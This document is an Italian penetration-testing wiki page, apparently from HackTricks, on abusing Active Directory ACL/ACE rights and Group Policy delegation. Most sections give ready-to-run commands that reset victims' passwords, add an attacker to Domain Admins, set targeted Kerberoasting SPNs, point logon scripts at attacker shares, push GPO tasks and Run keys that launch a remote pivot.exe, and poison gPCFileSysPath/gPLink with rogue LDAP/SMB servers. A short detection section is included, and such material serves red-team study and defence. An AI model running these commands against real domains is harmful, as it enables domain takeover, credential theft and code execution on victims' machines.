# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Abuso degli ACL/ACE di Active Directory

{{#include ../../../banners/hacktricks-training.md}}

**Questa pagina è principalmente un riepilogo delle tecniche descritte in** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **e** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Per maggiori dettagli, consulta gli articoli originali.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Per informazioni sull'abuso degli ACL degli oggetti eliminati e sulla riattivazione degli account, consulta [Riattivazione dal Cestino di Active Directory](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**Diritti GenericAll su un utente**

Questo privilegio concede a un aggressore il controllo completo sull'account utente bersaglio. Dopo aver verificato i diritti `GenericAll` con il comando `Get-ObjectAcl`, un aggressore può:

- **Modificare la password del bersaglio**: usando `net user <username> <password> /domain`, l'aggressore può reimpostare la password dell'utente.
- Da Linux, è possibile fare lo stesso tramite SAMR con Samba `net rpc`:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Se l'account è disabilitato, rimuovere il flag UAC**: `GenericAll` consente di modificare `userAccountControl`. Da Linux, BloodyAD può rimuovere il flag `ACCOUNTDISABLE`:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Kerberoasting mirato**: Assegna un SPN all'account dell'utente per renderlo vulnerabile al Kerberoasting, quindi usa Rubeus e targetedKerberoast.py per estrarre e tentare di decifrare gli hash dei ticket-granting ticket (TGT).

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **ASREPRoasting mirato**: Disabilita la pre-autenticazione per l'utente, rendendo il suo account vulnerabile all'ASREPRoasting.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Credenziali shadow / collegamento alle credenziali della chiave**: Con `GenericAll` su un utente, è possibile aggiungere una credenziale basata su certificato e autenticarsi come quell'utente senza cambiarne la password. Vedi:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**Diritti GenericAll su un gruppo**

Questo privilegio consente a un aggressore di modificare le appartenenze ai gruppi se dispone dei diritti `GenericAll` su un gruppo come `Domain Admins`. Dopo aver individuato il nome distinto del gruppo con `Get-NetGroup`, l'aggressore può:

- **Aggiungersi al gruppo Domain Admins**: è possibile farlo tramite comandi diretti o usando moduli come Active Directory o PowerSploit.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Da Linux è anche possibile usare BloodyAD per aggiungersi a gruppi arbitrari se si dispone dei diritti GenericAll/Write sulle appartenenze. Se il gruppo di destinazione è annidato in “Remote Management Users”, si ottiene immediatamente l'accesso WinRM agli host che riconoscono quel gruppo:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**GenericAll / GenericWrite / Write su computer/utente**

Disporre di questi privilegi su un oggetto computer o su un account utente consente di:

- **Delega vincolata basata sulle risorse Kerberos**: consente di assumere il controllo di un oggetto computer.
- **Credenziali shadow**: usa questa tecnica per impersonare un account computer o utente sfruttando i privilegi per creare credenziali shadow.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Spostare un oggetto in un'unità organizzativa con autorizzazioni ereditate

Un percorso può combinare **i diritti di spostamento su un account** con **i diritti di scrittura ereditati da un'unità organizzativa di destinazione**, anche quando nessuno dei due principal può inizialmente modificare gli attributi sensibili dell'account. Verifica le autorizzazioni di spostamento dell’oggetto di origine e `CreateChild` sulla destinazione, sposta l’oggetto, quindi controlla nuovamente la DACL effettiva. Ad esempio, `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` di powerview.py sposta l’utente; un gruppo controllato con `GenericWrite` ereditato su quell’OU può quindi aggiungere una [credenziale shadow](shadow-credentials.md). Lo spostamento non crea di per sé il diritto ereditato.<sup>[[18]](#references)</sup>

Se disponi di `GenericAll` su un’OU ma non di un ACE ereditato adeguato, `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` può aggiungerne uno per i relativi discendenti. Verifica separatamente l’account di destinazione: **per gli account protetti da AdminSDHolder l’ereditarietà è disabilitata**, quindi un ACE dell’OU può avere effetto sugli utenti normali ma non su un utente protetto. Vedi [AdminSDHolder e SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Esiste un percorso di abuso distinto quando uno script privilegiato di pulizia pianificata sceglie le OU in base ad ACE influenzati dall’attaccante, quindi esegue `Set-ADObject -Clear adminCount` **e** `$acl.SetAccessRuleProtection($False, $False)` sui relativi discendenti. Se puoi modificare la DACL dell’OU, assegna al gruppo esaminato dallo script l’ACE `ExtendedRight` o `GenericAll` necessario; verifica separatamente di poter avviare l’attività. L’attività privilegiata può quindi ripristinare l’ereditarietà su un account precedentemente protetto, consentendo all’ACE dell’OU di applicarsi. Conferma lo script esatto, l’autorizzazione di attivazione e la DACL risultante; la sola rimozione di `adminCount` non riattiva l’ereditarietà, e SDProp può proteggere nuovamente gli account che restano nei gruppi protetti.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty su un gruppo**

Se un utente dispone dei diritti `WriteProperty` su tutti gli oggetti di un gruppo specifico (ad es. `Domain Admins`), può:

- **Aggiungersi al gruppo Domain Admins**: combinando i comandi `net user` e `Add-NetGroupUser`, questo metodo consente di elevare i privilegi all’interno del dominio.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (appartenenza autonoma) su un gruppo**

Questo privilegio consente agli attaccanti di aggiungersi a gruppi specifici, come `Domain Admins`, tramite comandi che modificano direttamente l’appartenenza ai gruppi. La sequenza di comandi seguente consente di aggiungersi:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (appartenenza autonoma)**

Un privilegio simile consente agli attaccanti di aggiungersi direttamente ai gruppi modificandone le proprietà, se dispongono del diritto `WriteProperty` su tali gruppi. La verifica e l’esecuzione di questo privilegio avvengono tramite:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## <span class="translation-source-anchor" id="forcechangepassword"></span>**ForzaCambioPassword**

Disporre del diritto `ExtendedRight` su un utente per `User-Force-Change-Password` consente di reimpostarne la password senza conoscere quella attuale. La verifica di questo diritto e il suo sfruttamento possono essere effettuati tramite PowerShell o strumenti alternativi a riga di comando, che offrono diversi metodi per reimpostare la password di un utente, incluse sessioni interattive e comandi su una sola riga per ambienti non interattivi. I comandi spaziano dalle semplici istruzioni PowerShell all’uso di `rpcclient` su Linux, dimostrando la versatilità dei vettori di attacco.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner su un gruppo**

Se un attaccante scopre di avere diritti `WriteOwner` su un gruppo, può modificarne la proprietà e assegnarla a sé stesso. Ciò è particolarmente rilevante quando il gruppo in questione è `Domain Admins`, poiché cambiarne la proprietà consente un controllo più ampio sugli attributi e sull’appartenenza del gruppo. Il processo prevede l'identificazione dell'oggetto corretto tramite `Get-ObjectAcl` e poi l'uso di `Set-DomainObjectOwner` per modificarne il proprietario, tramite SID o nome.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite su User**

Questa autorizzazione consente a un aggressore di modificare le proprietà dell'utente. In particolare, con l'accesso `GenericWrite`, l'aggressore può modificare il percorso dello script di accesso di un utente per eseguire uno script dannoso al momento dell'accesso. A tal fine, si usa il comando `Set-ADObject` per aggiornare la proprietà `scriptpath` dell'utente bersaglio, facendola puntare allo script dell'aggressore.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

Può essere sufficiente un ACE `WriteProperty` più limitato, circoscritto all'[attributo `scriptPath` dell'utente](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e); `GenericWrite` non è necessario. Associare questo diritto sull'attributo a uno script scrivibile nell'albero `SYSVOL\<domain>\scripts` o `NETLOGON` del dominio, quindi valutare se è probabile che l'utente bersaglio acceda e raggiunga lo script. Lo script viene eseguito nel contesto di quell'utente al momento dell'accesso. Esaminare separatamente gli ACL effettivi di AD e quelli di file/condivisione: un ACE Allow corrispondente o una directory scrivibile, da soli, non dimostrano che il percorso sia completo.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite su Group**

Con questo privilegio, gli aggressori possono manipolare l'appartenenza ai gruppi, ad esempio aggiungendo sé stessi o altri utenti a gruppi specifici. Il processo prevede la creazione di un oggetto credenziale, il suo utilizzo per aggiungere o rimuovere utenti da un gruppo e la verifica delle modifiche all'appartenenza tramite comandi PowerShell.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Da Linux, Samba `net` può aggiungere o rimuovere membri quando si dispone di `GenericWrite` sul gruppo (utile quando PowerShell/RSAT non è disponibile):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

Essere proprietari di un oggetto AD e disporre dei privilegi `WriteDACL` su di esso consente a un aggressore di assegnarsi i privilegi `GenericAll` sull'oggetto. Ciò si ottiene manipolando ADSI, il che consente il controllo completo dell'oggetto e la possibilità di modificarne l'appartenenza ai gruppi. Ciononostante, esistono limitazioni quando si cerca di sfruttare questi privilegi usando i cmdlet `Set-Acl` / `Get-Acl` del modulo Active Directory.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Acquisizione rapida del controllo con WriteDACL/WriteOwner (PowerView)

Se si dispone di `WriteOwner` e `WriteDacl` su un utente o un account di servizio, è possibile assumerne il controllo completo e reimpostarne la password con PowerView senza conoscere quella precedente:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Se si dispone solo di `WriteOwner`, potrebbe essere necessario prima cambiare il proprietario e impostare sé stessi:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Dopo aver reimpostato la password, verificare l'accesso usando un protocollo qualsiasi (SMB/LDAP/RDP/WinRM).

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Replica del dominio (DCSync)**

L'attacco DCSync sfrutta specifiche autorizzazioni di replica sul dominio per simulare un controller di dominio e sincronizzare dati, comprese le credenziali degli utenti. Questa potente tecnica richiede autorizzazioni come `DS-Replication-Get-Changes`, che consentono agli aggressori di estrarre informazioni sensibili dall'ambiente AD senza accedere direttamente a un controller di dominio.<sup>[[5]](#references)</sup> [**Scopri di più sull'attacco DCSync qui.**](../dcsync.md)

## Delega GPO <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>Delega delle GPO

L'accesso delegato alla gestione degli oggetti Criteri di gruppo (GPO) può comportare notevoli rischi per la sicurezza. Ad esempio, se a un utente come `offense\spotless` vengono delegati i diritti di gestione delle GPO, potrebbe disporre di privilegi quali **WriteProperty**, **WriteDacl** e **WriteOwner**. Queste autorizzazioni possono essere sfruttate per scopi malevoli, come rilevato con PowerView: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>Enumerazione delle autorizzazioni delle GPO

Per individuare le GPO configurate in modo errato, è possibile concatenare i cmdlet di PowerSploit. In questo modo si possono scoprire le GPO che un utente specifico è autorizzato a gestire: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Computer a cui è applicato un determinato criterio**: è possibile determinare a quali computer si applica una GPO specifica, così da comprendere la portata del potenziale impatto. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Criteri applicati a un determinato computer**: per vedere quali criteri sono applicati a un computer specifico, è possibile usare comandi come `Get-DomainGPO`.

**Unità organizzative a cui è applicato un determinato criterio**: è possibile individuare le unità organizzative (OU) interessate da un determinato criterio usando `Get-DomainOU`.

È inoltre possibile usare lo strumento [**GPOHound**](https://github.com/cogiceo/GPOHound) per enumerare le GPO e individuarne i problemi.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>Sfruttamento delle GPO - New-GPOImmediateTask

Le GPO configurate in modo errato possono essere sfruttate per eseguire codice, ad esempio creando un'attività pianificata immediata. Questo può servire ad aggiungere un utente al gruppo degli amministratori locali sui computer interessati, aumentando notevolmente i privilegi:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>Modulo GroupPolicy - Sfruttamento delle GPO

Se installato, il modulo GroupPolicy consente di creare e collegare nuove GPO e di impostare preferenze, come i valori del Registro di sistema, per eseguire backdoor sui computer interessati. Questo metodo richiede che la GPO venga aggiornata e che un utente acceda al computer perché venga eseguito:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse - Sfruttamento delle GPO

SharpGPOAbuse offre un metodo per sfruttare le GPO esistenti aggiungendo attività o modificando impostazioni, senza dover creare nuove GPO. Questo strumento richiede di modificare GPO esistenti oppure di usare gli strumenti RSAT per crearne di nuove prima di applicare le modifiche:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Forzare l'aggiornamento dei criteri

Gli aggiornamenti delle GPO avvengono in genere ogni 90 minuti circa. Per accelerare il processo, soprattutto dopo aver apportato una modifica, è possibile usare il comando `gpupdate /force` sul computer di destinazione per forzare un aggiornamento immediato dei criteri. Questo comando assicura che le modifiche alle GPO vengano applicate senza attendere il successivo ciclo di aggiornamento automatico.

### <span class="translation-source-anchor" id="under-the-hood"></span>Dietro le quinte

Esaminando le attività pianificate per una determinata GPO, come `Misconfigured Policy`, è possibile confermare l'aggiunta di attività come `evilTask`. Queste attività vengono create tramite script o strumenti da riga di comando con l'obiettivo di modificare il comportamento del sistema o aumentare i privilegi.

La struttura dell'attività, come illustrato nel file di configurazione XML generato da `New-GPOImmediateTask`, descrive i dettagli dell'attività pianificata, compresi il comando da eseguire e i relativi trigger. Questo file mostra come vengono definite e gestite le attività pianificate nelle GPO e offre un metodo per eseguire comandi o script arbitrari nell'ambito dell'applicazione dei criteri.

### <span class="translation-source-anchor" id="users-and-groups"></span>Utenti e gruppi

I GPO consentono anche di manipolare le appartenenze di utenti e gruppi nei sistemi di destinazione. Modificando direttamente i file dei criteri Users and Groups, gli aggressori possono aggiungere utenti a gruppi privilegiati, come il gruppo locale `administrators`. Ciò è possibile delegando le autorizzazioni di gestione dei GPO, che consente di modificare i file dei criteri per aggiungere nuovi utenti o cambiare le appartenenze ai gruppi.

Il file di configurazione XML di Users and Groups descrive come vengono implementate queste modifiche. Aggiungendo voci a questo file, è possibile concedere privilegi elevati a utenti specifici su tutti i sistemi interessati. Questo metodo offre un approccio diretto all'escalation dei privilegi tramite la manipolazione dei GPO.

Per impostazioni di sicurezza quali l'appartenenza ai gruppi locali e i diritti utente, esaminare anche il modello GPO applicato in `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` e l'ACL della directory `SecEdit`. Una directory o un file scrivibile è un elemento da approfondire: l'accesso effettivo alla condivisione SYSVOL, le ACL di negazione ed ereditate, le autorizzazioni del contenitore Group Policy, l'ambito dei criteri e l'aggiornamento dei client determinano comunque se una modifica può avere effetto. La sola appartenenza a un gruppo chiamato «GPO Managers» non garantisce i diritti di modifica. [Microsoft documenta questo percorso del modello e la distinzione tra contenitore e modello di Group Policy.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Inoltre, si possono prendere in considerazione metodi aggiuntivi per eseguire codice o mantenere la persistenza, come sfruttare gli script di accesso/disconnessione, modificare le chiavi del registro per gli avvii automatici, installare software tramite file .msi o modificare le configurazioni dei servizi. Queste tecniche offrono diversi modi per mantenere l'accesso e controllare i sistemi di destinazione abusando dei GPO.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Reindirizzamento del recupero di GPC/GPT a servizi non autorizzati autenticati

Un GPO è composto da un **contenitore di Group Policy (GPC)** LDAP con metadati e da un **modello di Group Policy (GPT)** ospitato su SMB, che contiene i file dei criteri. Durante l'aggiornamento, il client segue il `gPLink` del contenitore, legge il GPC indicato e il relativo `gPCFileSysPath`, quindi scarica il GPT dal percorso UNC. Di conseguenza, l'accesso in scrittura al GPC stesso o al `gPLink` di un'unità organizzativa, di un sito o di un dominio può essere trasformato nell'elaborazione di criteri con privilegi elevati.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>Avvelenamento di `gPCFileSysPath` con GPOddity

Se il principal controllato può scrivere nel GPC di destinazione (direttamente o tramite **relay NTLM verso LDAP**), sostituire `gPCFileSysPath` con un percorso UNC ospitato dall'attaccante. [GPOddity](https://github.com/synacktiv/GPOddity) automatizza la modifica LDAP e serve un GPT malevolo contenente file di criteri basati su moduli o un'attività immediata che il client Group Policy esegue come `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Una condivisione SMB anonima o che non richiede credenziali non è sufficiente sui client Windows attuali: SMB Secure Negotiate richiede la prova dell'avvenuta autenticazione, quindi il servizio non autorizzato deve convalidare l'identità di dominio, ricavare la chiave di sessione SMB e firmare correttamente le proprie risposte. In modalità incorporata, configurare GPOddity con un account computer controllato e la relativa chiave del servizio, quindi selezionare un payload lato computer o lato utente nella sezione `[COMMANDS]`.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Caso particolare dei GPO utente:** dopo MS16-072, Windows crea ancora due sessioni SMB2 nella **stessa connessione TCP**: la sessione utente legge `GPT.INI`, quindi la sessione dell'account computer legge la configurazione effettiva, ad esempio `ScheduledTasks.xml`. Un server non autorizzato deve quindi indicizzare lo stato di autenticazione, le chiavi di sessione e quelle di firma in base a `SessionId` SMB2, non solo al socket. Il fork di Scapy integrato in GPOddity/OUned implementa questa funzionalità tramite `SMBStreamSocketMultiplexing` e un `SMBServer` compatibile con il multiplexing; i server Impacket/Scapy a sessione singola riutilizzano altrimenti lo stato di firma errato e non funzionano con i criteri utente.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>Avvelenamento di `gPLink` con OUned

Con `WriteGPLink`, `GenericWrite` o un controllo equivalente su un'unità organizzativa, un sito o un dominio, un attaccante può aggiungere un collegamento il cui DN GPC è servito da un host LDAP sotto il suo controllo. Questa tecnica è stata presentata inizialmente da Petros Koutroumpis; [OUned](https://github.com/synacktiv/OUned) automatizza la scrittura LDAP e la catena GPC/GPT malevola.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

La vittima esegue prima l'autenticazione al servizio LDAP controllato dall'aggressore e riceve un GPC il cui `gPCFileSysPath` punta al servizio SMB controllato dall'aggressore; quindi si autentica a SMB e applica il GPT fornito. OUned necessita quindi di un account con uno SPN LDAP, di un account computer con uno SPN HOST per SMB (lo stesso account computer può soddisfare entrambi i requisiti) e di una risoluzione DNS o di un inoltro inverso che indirizzi le porte 389 e 445 all'host dell'operatore.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

Il server LDAP Scapy integrato in OUned convalida Kerberos/SPNEGO usando la chiave effettiva del servizio controllato e fornisce dati GPC arbitrari da JSON. La chiave JSON vuota rappresenta rootDSE, i prefissi `base64:` indicano valori binari e il server supporta le operazioni add/delete/modify/search e le ricerche `BASE`, `LEVEL` e `SUBTREE`; può negoziare l'assenza di protezione, l'integrità o la riservatezza. Questo rende il servizio riutilizzabile quando un altro componente Windows segue un riferimento LDAP controllato da un aggressore, ma richiede LDAP autenticato.<sup>[[15]](#references)</sup>

Non dare per scontato che sincronizzare la password di un account in un dominio fittizio riproduca tutte le chiavi Kerberos: RC4 deriva dalla password, mentre il meccanismo AES string-to-key usa anche un salt derivato dal nome host/dominio dell'entità. Fornire la chiave AES effettiva dell'account a `KerberosSSP` evita di dover forzare RC4 modificando in modo rilevabile `msDS-SupportedEncryptionTypes`, attributo dell'account computer modificabile autonomamente.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Indicatori per il rilevamento

Correla le modifiche a `gPCFileSysPath` o `gPLink` con le modifiche alla versione dei GPO e con nuovi XML di attività immediate/pianificate. Esamina i collegamenti a contesti di denominazione imprevisti, gli host UNC esterni all'insieme di DC/SYSVOL approvati, i record DNS che reindirizzano i nomi degli account computer e i ticket di servizio LDAP/CIFS per account computer insoliti, nonché le modifiche a `msDS-SupportedEncryptionTypes` che abilitano RC4.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Collegamento di GPO del sito tra domini da un controller di dominio figlio

Gli oggetti sito di AD si trovano nel contesto di denominazione Configuration dell’intera foresta, non in un’unità organizzativa di dominio. Se controlli **SYSTEM su un controller di dominio figlio scrivibile**, puoi modificare `gPLink` di un sito tramite la replica Configuration locale di quel controller. Una GPO ospitata nel dominio figlio può quindi raggiungere i computer di altri domini che si trovano nel sito, incluso un controller di dominio radice. Ciò non dipende dall’iniezione di SID attraverso la relazione di trust. È diverso dall’avere un’ACE `WriteGPLink` delegata sul sito: il solo token di un amministratore del dominio figlio non costituisce il contesto di sicurezza necessario.<sup>[[19]](#references)[[20]](#references)</sup>

Individua il sito del controller di dominio di destinazione con `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Prepara una GPO del dominio figlio con un’azione **lato computer** , come l’Attività immediata descritta [sopra](#abuse-gpo---new-gpoimmediatetask). GroupPolicyBackdoor può inserire un’attività con un filtro per nome del computer, limitando quali host del sito la eseguono.<sup>[[20]](#references)[[22]](#references)</sup> Verifica che il computer di destinazione disponga delle autorizzazioni **Lettura** e **Applica Criteri di gruppo** sulla GPO del dominio figlio e possa raggiungere il relativo GPC/GPT tramite LDAP e SMB.<sup>[[20]](#references)[[24]](#references)</sup>

Da una shell eseguita come SYSTEM **sul controller di dominio figlio**, indirizza `New-GPLink` allo stesso controller usando `-Server`. Senza questa opzione, il cmdlet potrebbe contattare un altro controller di dominio, sul quale il SID SYSTEM locale del controller figlio non conferisce alcuna autorità di scrittura sul sito. Specifica `-Domain` affinché il cmdlet risolva la GPO nel dominio figlio.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Attendi la replica della partizione Configuration e l’aggiornamento dei criteri, quindi verifica i **criteri risultanti sul controller di dominio di destinazione**, non soltanto il valore di `gPLink`. Il percorso fallisce se la destinazione non può accedere all'oggetto Criteri di gruppo del dominio figlio o viene esclusa dai filtri. Per il contesto relativo ai confini di attendibilità, consulta [l'escalation dei privilegi nella foresta](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + dirottamento del percorso UNC (ARP spoofing)

`WriteGPLink` su un'unità organizzativa o un dominio consente di modificare l'attributo `gPLink` del contenitore di destinazione e di **forzare l'applicazione di un GPO esistente** senza modificare il GPO stesso. Questo è interessante quando il GPO collegato fa già riferimento a contenuti remoti tramite **percorsi UNC** (`\\HOST\share\...`), perché gli utenti autenticati possono leggere **SYSVOL** e cercare offline criteri riutilizzabili.<sup>[[11]](#references)</sup>

Procedura generale:

1. Usa BloodHound per individuare un'entità con `WriteGPLink` su un'unità organizzativa e enumerare computer/utenti al suo interno.
2. Clona `SYSVOL` in sola lettura e analizza i GPO cercando **l'installazione del software**, le **mappature delle unità** (`Drives.xml`) e gli **script di accesso/avvio** che fanno riferimento a percorsi UNC.
3. Preferisci i criteri che puntano a un **nome host diretto** (ad esempio `\\DC02\share\pkg.msi`) anziché i percorsi DFS/namespace di dominio, perché è più facile reindirizzare i percorsi basati sul nome host usando lo spoofing L2.
4. Aggiungi il GUID del GPO scelto a `gPLink` dell'unità organizzativa di destinazione, in modo che la vittima elabori quel criterio già esistente.
5. All'interno dello stesso dominio broadcast, esegui ARP spoofing sull'host UNC e associa localmente il suo IP (`ip addr add <target_ip>/32 dev <iface>`) affinché il traffico SMB della vittima raggiunga il tuo host.
